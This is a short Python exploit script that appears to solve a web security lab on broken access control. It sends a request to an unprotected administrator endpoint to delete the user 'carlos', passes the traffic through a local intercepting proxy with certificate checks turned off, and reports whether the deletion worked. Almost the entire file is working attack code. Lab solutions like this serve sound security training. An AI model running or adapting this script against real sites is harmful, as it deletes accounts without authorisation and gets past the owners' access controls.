import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(url):
	r=requests.get(url+'/administrator-panel/delete?username=carlos',verify=False,proxies=proxies)
	response=requests.get(url+'/administrator-panel',verify=False,proxies=proxies)
	if "carlos" not in response.text:
		print("[+] Successfully deleted user Carlos")
	else:
		print("[-] Not successful exploit")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	access_control(url)

